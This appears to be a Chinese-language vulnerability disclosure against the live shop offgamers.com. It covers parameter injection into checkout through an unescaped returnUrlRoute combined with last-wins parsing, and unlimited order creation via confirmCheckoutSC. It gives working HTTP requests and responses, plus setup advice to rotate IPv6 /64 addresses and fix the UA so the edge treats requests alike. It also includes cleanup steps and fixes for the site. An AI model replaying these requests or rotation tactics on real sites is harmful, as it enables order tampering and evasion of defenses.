# OffGamers www 结算链两处缺陷（finding_id=365）

目标：https://www.offgamers.com
类别：业务逻辑 / 客户端参数信任 + 订单幂等缺失
定级：medium（实际扣款、资金增益未证实，未主张）

---

## 0. 前置与通用要求

- 一个已登录的普通 Regular 账号会话（Cookie: OGMV4SESID=...; u_valid=...，值已脱敏）。
- 出口能到 Akamai IPv6 边缘；本机存在系统/透明代理时**必须** `--noproxy '*'`（否则拿到代理页或改写 body，结论全错）。
- 建议每次请求换一个未使用过的 IPv6 /64，串行 ≥2s。本源曾用 `curl -6 --noproxy '*'`，源地址形如 `2a01:e5c0:f46e::b001`。
- UA 固定为真实 Chrome UA（`$ARTEX_UA`），避免被边缘层分流到不同源站行为。

---

## 1. 缺陷 A：returnUrlRoute 客户端参数注入

### 根因
1. legacy 路由 `/site/index/<path>` 把**解码后的原始请求路径**写进页面内联配置 `config.origin`，`&` `?` `#` `%` 不做转义（只有 `/` `\` `"` 与 JSON 控制符被 JSON 转义）。
2. 前端 `main.js` 的 `pfv_compile_data()`（`confirmed == 13` 分支）把 `config.origin` 直接字符串拼进结算 POST body：
   ```js
   extra += '&returnUrlRoute=' + config.origin + '&returnUrlQuery=' + config.url_params;
   ```
   之后 `make_checkout_req` → `jQuery.ajax({type:'POST', url: config.CHECKOUT_AJAX_URL+'/buyNow/buy?action=buy_code', data: pass_data})`。
3. 服务端 PHP 对重复表单参数取**最后一个值**（last-wins），于是 `returnUrlRoute` 里夹带的 `&products_id=` / `&buyqty=` / `&confirmed=` 变成新的有效参数，覆盖原始值。

### 判据 1：config.origin 未转义
请求：
```http
GET /site/index/zzqA<r>b&x=zzq<r>c&y=1.js HTTP/2
Host: www.offgamers.com
User-Agent: <Chrome UA>
```
响应：
```text
HTTP/2 200, content-type: text/html
server-timing: cdn-cache; desc=MISS
body 内联配置：
"origin":"\/site\/index\/zzqA<r>b&x=zzq<r>c&y=1.js"
```
（`& ? = # %` 原样保留；判定：只要 `&` 未被转成 `\u0026` 即为命中。）

### 判据 2：真实浏览器确实把 origin 拼进了 body
真实 Chromium harness 捕获（页面点击确认下单时）：
```text
buyqty=1&product_bundle=&products_id=1234&cpt_id=2&delivery_mode=x&confirmed=13
&returnUrlRoute=/site/index/x&products_id=9&buyqty=999&confirmed=13&returnUrlQuery=[]
```
→ `returnUrlRoute` 里的 `&` 已把后续内容切成了独立表单参数。

### 判据 3：服务端 last-wins（confirmed 分支切换）
```http
POST /en/checkout/buyNow/buy?action=buy_code HTTP/2
Host: www.offgamers.com
Cookie: OGMV4SESID=<REDACTED>; u_valid=<REDACTED>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

buyqty=-1&product_bundle=no&products_id=226854&cpt_id=2&delivery_mode=5&confirmed=12&confirmed=14
```
响应：
```json
{"msg4top":"[1002-5] ERROR_CHECKOUT_QUANTITY_NOT_ALLOWED","err":1,"cfm":"14","next_is":"go_chkout"}
```
反向（`confirmed=14&confirmed=12`）→ `"cfm":"12","next_is":"confirm_order"`。
→ confirmed 取最后值，可把普通支付确认分支改成 store-credit 结算分支。

### 判据 4：注入的 buyqty 进入金额计算
```http
POST /en/checkout/buyNow/buy?action=buy_code
Content-Type: application/x-www-form-urlencoded

buyqty=1&product_bundle=no&products_id=226854&cpt_id=2&delivery_mode=5&confirmed=12&returnUrlRoute=/site/index/zzqY&buyqty=2&returnUrlQuery=[]
```
响应（3642B）：
```json
{"line_total":"&#163; 237.00", ...}
```
对照：`buyqty=1` → `&#163; 118.50`；注入 `buyqty=5` → `&#163; 592.50`。

### 判据 5：cfm=13 时 products_id 同样被覆盖（只读、不建单）
```http
POST /en/checkout/buyNow/buy?action=buy_code

buyqty=1&product_bundle=no&products_id=226854&cpt_id=2&delivery_mode=5&confirmed=13&returnUrlRoute=/site/index/zzq&products_id=999999999&returnUrlQuery=[]
```
响应（243B）：
```json
{"msg4top":"[1002-3] Quantity requested not available...","cfm":"13","next_is":"confirm_order"}
```
随后 `GET /en/account/view-order-review` → “No new orders to review right now.”（证明未落单，保持只读）。

### 影响边界
攻击者构造的 legacy 页 URL（路径里带 `&products_id=…&buyqty=…`）被已登录受害者点击确认下单后，受害者「预览看到的商品/数量」与「实际提交的订单参数」不一致，具备交易误导/结算参数污染的潜在资金面；本次未执行真实成功建单，扣款未证实。

---

## 2. 缺陷 B：confirmCheckoutSC 无幂等、无上限

### 根因
`/account/store-credit/index` 只把充值意图写进会话；`/en/checkout/buyNow/confirmCheckoutSC` 每次 GET 都会基于会话中残留的意图新建订单并生成独立支付表单，既不校验是否已建过单，也不限制次数。

### 复现
```http
# ① 提交一次合法充值意图
POST /account/store-credit/index HTTP/2
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

customcurcode=GBP&customqty=11
# → 302 Location: https://www.offgamers.com/en/checkout/buyNow/confirmCheckoutSC

# ② 第一次确认
GET /en/checkout/buyNow/confirmCheckoutSC
# → 302 Location: …/redirectToPG?oid=47847228
# 订单页 /en/account/purchase/order/47847228 → Qty=1 / Unit Price £11.00 / pending

# ③ 不发任何新 POST，5s 后再 GET 同一 URL
GET /en/checkout/buyNow/confirmCheckoutSC
# → 302 Location: …/redirectToPG?oid=47847229   ← 新订单号，幂等被证否

# ④ 并发两路（不同 IPv6 /64，同会话）
GET /en/checkout/buyNow/confirmCheckoutSC  → oid=47847234
GET /en/checkout/buyNow/confirmCheckoutSC  → oid=47847235
# 47847235 订单页 Qty=1 / Amount £11.00 / pending
```
同一会话最终从**单次充值意图**重建出 5 张 £11.00 待付单（另 1 张 £10.00 来自 `customqty=10.99` 的残留意图），全部 pending。

### 清理（必做）
```http
POST /account/cancel-purchase
Content-Type: application/x-www-form-urlencoded

orderId=<oid>
```
→ `HTTP 200 {"status":1,"errorMsg":"Order Has Been Cancelled"}`；回读订单页 `data-status-code="cancelled"`，`Qty×Unit=Amount` 自洽。

### 证伪条件（怎么判死）
- 重复 GET 返回同一 oid（幂等）→ 不成立；
- 重复 GET 返回错误/404 而不建单 → 不成立；
- 并发两次只产生一个 oid → 不成立。
本次已用 `47847228→47847229` 递增新 oid 与并发两 oid 排除。

### 影响边界
只能用自己已认证的会话为自己创建待付订单（不能指定他人、不能超出已提交的合法金额），每单仍需真实付款，未造成余额或资金增加。实际危害为待付订单/支付权证无限增殖、订单簿污染与支付凭据面扩大（可与边缘缓存/支付页重放类问题叠加放大）。

---

## 3. 修复建议（给防守方）
- `returnUrlRoute` 改为固定白名单路由，禁止把原始请求路径/查询串带入结算 body；`config.origin` 输出时对 `& ? # %` 做转义。
- 服务端对重复参数显式拒绝或规范化（不接受 last-wins），结算参数唯一可信来源为会话中的购物车。
- `confirmCheckoutSC` 加幂等键/一次性 token：同一会话意图只允许建一单，重复请求返回已有订单而非新建。